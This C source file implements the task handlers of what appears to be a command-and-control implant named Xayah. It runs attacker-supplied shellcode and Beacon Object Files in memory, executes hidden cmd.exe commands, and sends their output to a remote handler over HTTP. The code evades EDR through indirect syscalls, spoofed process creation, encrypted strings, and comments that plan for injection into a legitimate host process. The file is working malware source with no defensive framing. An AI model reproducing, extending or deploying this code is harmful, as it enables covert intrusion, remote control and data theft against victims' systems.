/*
 * Tasks.c: Task handlers received from the handler
 *
 * Each handler receives a PXPARSER positioned after the cmd_id.
 * Data is in little-endian format (sent by the Go handler).
 */
#include <Xayah.h>
#include <Tasks.h>
#include <Package.h>
#include <Transport.h>
#include <Evasion.h>
#include <Memory.h>
#include <CoffeeLdr.h>

/* ------------------------------------------------------------------ */
/* Send console output to the handler                                  */
/* ------------------------------------------------------------------ */

XAYAH VOID TransmitOutput( INT Type, PCHAR Data, INT Length )
{
    NAMESPACE_XAYAH

    PXBUFFER Output = BufferNew();
    if ( !Output ) return;

    XBUFFER Response = { 0 };

    /* Header */
    BufferAddInt32( Output, 0 );                           /* size placeholder */
    BufferAddInt32( Output, XAYAH_MAGIC );
    BufferAddInt32( Output, Instance->Session.AgentID );

    /* OUTPUT command */
    BufferAddInt32( Output, XAYAH_CMD_OUTPUT );
    BufferAddInt32( Output, (UINT32)Type );
    BufferAddData(  Output, Data, (UINT32)Length );

    BUFFER_UPDATE_SIZE( Output );

    HttpSend( Instance->Config.Hosts, Output, &Response );

    if ( Response.Buffer ) {
        Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Response.Buffer );
        Response.Buffer = NULL;
    }

    BufferDestroy( Output );
}

XAYAH VOID TransmitPrintf( INT Type, PCHAR Format, ... )
{
    /* No vsnprintf without CRT: format string is transmitted directly */
    TransmitOutput( Type, Format, (INT)StringLengthA( Format ) );
}

/* ------------------------------------------------------------------ */
/* TASK_CHECKIN: resend metadata (triggered by command)               */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskCheckin( PXPARSER Parser )
{
    TransmitOutput( XAYAH_CB_INFO, "checkin", 7 );
}

/* ------------------------------------------------------------------ */
/* TASK_SLEEP: update the polling interval                            */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskSleep( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 NewSleep = ParseInt32( Parser ); /* ms, LE */

    if ( NewSleep < 100 )     NewSleep = 100;      /* minimum 100 ms */
    if ( NewSleep > 3600000 ) NewSleep = 3600000;  /* maximum 1 hour */

    Instance->Sleep = NewSleep;

    TransmitOutput( XAYAH_CB_GOOD, "sleep updated", 13 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELLEX: execute shellcode inside the current process         */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShellEx( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 ShellSize = 0;
    PVOID  ShellCode = ParseBytes( Parser, &ShellSize );
    PVOID  Exec      = NULL;
    DWORD  OldProt   = 0;

    if ( !ShellCode || ShellSize == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellex: empty payload", 22 );
        return;
    }

    /* Allocate and copy the shellcode */
    Exec = NtHeapAlloc( ShellSize );
    if ( !Exec ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellex: alloc failed", 21 );
        return;
    }
    MemCopy( Exec, ShellCode, ShellSize );

    /* Make the region executable via indirect syscall (NtProtectVirtualMemory)
     *: RIP seen by EDR/kernel is inside ntdll, not inside our shellcode. */
    SIZE_T  ProtSize = ShellSize;
    PVOID   ProtBase = Exec;
    NTSTATUS ProtSt  = SysNtProtectVirtualMemory(
                           NtCurrentProcess(), &ProtBase, &ProtSize,
                           PAGE_EXECUTE_READ, &OldProt );
    if ( ProtSt < 0 ) {
        NtHeapFree( Exec );
        TransmitOutput( XAYAH_CB_ERROR, "shellex: protect failed", 23 );
        return;
    }

    /* Direct execution (function call) */
    ( (VOID(*)())Exec )();

    /* Cleanup: restore original protection */
    SysNtProtectVirtualMemory( NtCurrentProcess(), &ProtBase, &ProtSize, OldProt, &OldProt );
    NtHeapFree( Exec );

    TransmitOutput( XAYAH_CB_GOOD, "shellex: done", 13 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELL: execute a command via cmd.exe /c, capture output       */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShell( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 CmdLen  = 0;
    PCHAR  CmdData = (PCHAR)ParseBytes( Parser, &CmdLen );

    if ( !CmdData || CmdLen == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shell: empty command", 20 );
        return;
    }

    /* ---- Build "cmd.exe /c <command>" -------------------------------- */
    /* Decrypt "cmd.exe /c " from encrypted string table (XS_SHELL_CMD). */
    /* No plaintext prefix in the shellcode .rdata section.               */
    PCHAR  CmdPrefix  = XStrDup( XS_SHELL_CMD );
    UINT32 PrefixLen  = CmdPrefix ? StringLengthA( CmdPrefix ) : 0;
    UINT32 FullLen    = PrefixLen + CmdLen + 1;

    PCHAR FullCmd = (PCHAR)NtHeapAlloc( FullLen );
    if ( !FullCmd ) {
        if ( CmdPrefix ) { RtlSecureZeroMemory( CmdPrefix, PrefixLen ); NtHeapFree( CmdPrefix ); }
        TransmitOutput( XAYAH_CB_ERROR, "shell: alloc failed", 19 );
        return;
    }
    if ( CmdPrefix ) MemCopy( FullCmd, CmdPrefix, PrefixLen );
    MemCopy( FullCmd + PrefixLen, CmdData, CmdLen );
    FullCmd[ PrefixLen + CmdLen ] = '\0';

    if ( CmdPrefix ) {
        RtlSecureZeroMemory( CmdPrefix, PrefixLen );
        NtHeapFree( CmdPrefix );
        CmdPrefix = NULL;
    }

    /* ---- Pipe for stdout + stderr redirect --------------------------- */
    SECURITY_ATTRIBUTES Sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    HANDLE hReadPipe  = NULL;
    HANDLE hWritePipe = NULL;

    if ( !Instance->Win32.CreatePipe( &hReadPipe, &hWritePipe, &Sa, 0 ) ) {
        RtlSecureZeroMemory( FullCmd, FullLen );
        NtHeapFree( FullCmd );
        TransmitOutput( XAYAH_CB_ERROR, "shell: pipe failed", 18 );
        return;
    }

    /* ---- STARTUPINFOA: redirect stdout+stderr, hide window ----------- */
    STARTUPINFOA       Si = { 0 };
    PROCESS_INFORMATION Pi = { 0 };

    Si.cb          = sizeof(STARTUPINFOA);
    Si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    Si.wShowWindow = SW_HIDE;
    Si.hStdOutput  = hWritePipe;
    Si.hStdError   = hWritePipe;
    Si.hStdInput   = NULL;

    BOOL Created = SpoofCreateProcessA(
        NULL,           /* lpApplicationName: let Windows find cmd.exe */
        FullCmd,        /* lpCommandLine */
        NULL, NULL,
        TRUE,           /* bInheritHandles: required for pipe redirect */
        CREATE_NO_WINDOW,
        NULL, NULL,
        &Si, &Pi
    );

    RtlSecureZeroMemory( FullCmd, FullLen );
    NtHeapFree( FullCmd );
    FullCmd = NULL;

    /* Close write end: if we hold it open ReadFile never returns EOF */
    Instance->Win32.CloseHandle( hWritePipe );
    hWritePipe = NULL;

    if ( !Created ) {
        Instance->Win32.CloseHandle( hReadPipe );
        TransmitOutput( XAYAH_CB_ERROR, "shell: CreateProcess failed", 27 );
        return;
    }

    /* ---- Read output loop ------------------------------------------- */
    PVOID  OutBuf  = NULL;
    UINT32 OutLen  = 0;

    PCHAR Chunk = (PCHAR)NtHeapAlloc( 4096 );
    if ( Chunk ) {
        DWORD Read = 0;
        while ( Instance->Win32.ReadFile( hReadPipe, Chunk, 4095, &Read, NULL ) && Read > 0 ) {
            if ( OutBuf )
                OutBuf = NtHeapReAlloc( OutBuf, OutLen + Read );
            else
                OutBuf = NtHeapAlloc( OutLen + Read );

            if ( !OutBuf ) { OutLen = 0; break; }

            MemCopy( (PBYTE)OutBuf + OutLen, Chunk, Read );
            OutLen += Read;
        }
        RtlSecureZeroMemory( Chunk, 4096 );
        NtHeapFree( Chunk );
    }

    /* Wait for the child to exit (generous timeout for long commands) */
    Instance->Win32.WaitForSingleObjectEx( Pi.hProcess, 30000, FALSE );

    /* ---- Send output ------------------------------------------------- */
    if ( OutBuf && OutLen > 0 ) {
        TransmitOutput( XAYAH_CB_GOOD, (PCHAR)OutBuf, (INT)OutLen );
        RtlSecureZeroMemory( OutBuf, OutLen );
        NtHeapFree( OutBuf );
    } else {
        TransmitOutput( XAYAH_CB_INFO, "(no output)", 11 );
    }

    /* ---- Cleanup ----------------------------------------------------- */
    Instance->Win32.CloseHandle( Pi.hProcess );
    Instance->Win32.CloseHandle( Pi.hThread );
    Instance->Win32.CloseHandle( hReadPipe );
}

/* ------------------------------------------------------------------ */
/* TASK_INLINE_EXECUTE: run a Beacon Object File (COFF) in-process    */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskInlineExecute( PXPARSER Parser )
{
    UINT32 ObjSize = 0;
    PVOID  Object  = ParseBytes( Parser, &ObjSize );
    DWORD  Status  = 0;

    if ( ! Object || ObjSize == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "inline-execute: empty object", 28 );
        return;
    }

    TransmitOutput( XAYAH_CB_INFO, "inline-execute: loading BOF", 27 );

    Status = CoffeeLdr( STRING( "go" ), Object, ObjSize, NULL, 0 );

    if ( Status != 0 )
        TransmitOutput( XAYAH_CB_ERROR, "inline-execute: CoffeeLdr failed", 32 );
    else
        TransmitOutput( XAYAH_CB_GOOD, "inline-execute: done", 20 );
}

/* ------------------------------------------------------------------ */
/* TASK_EXIT: clean shutdown                                          */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskExit( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    /* Free session buffers */
    if ( Instance->Session.MetaData )
        BufferDestroy( (PXBUFFER)Instance->Session.MetaData );
    if ( Instance->Session.TaskGet )
        BufferDestroy( (PXBUFFER)Instance->Session.TaskGet );

    /* Exit the current thread: avoid TerminateProcess to not kill a
     * legitimate host process if injected. */
    Instance->Win32.WaitForSingleObjectEx( (HANDLE)-2, 0, FALSE );
    /* Thread exits naturally when XayahRoutine returns */
    while ( TRUE );
}
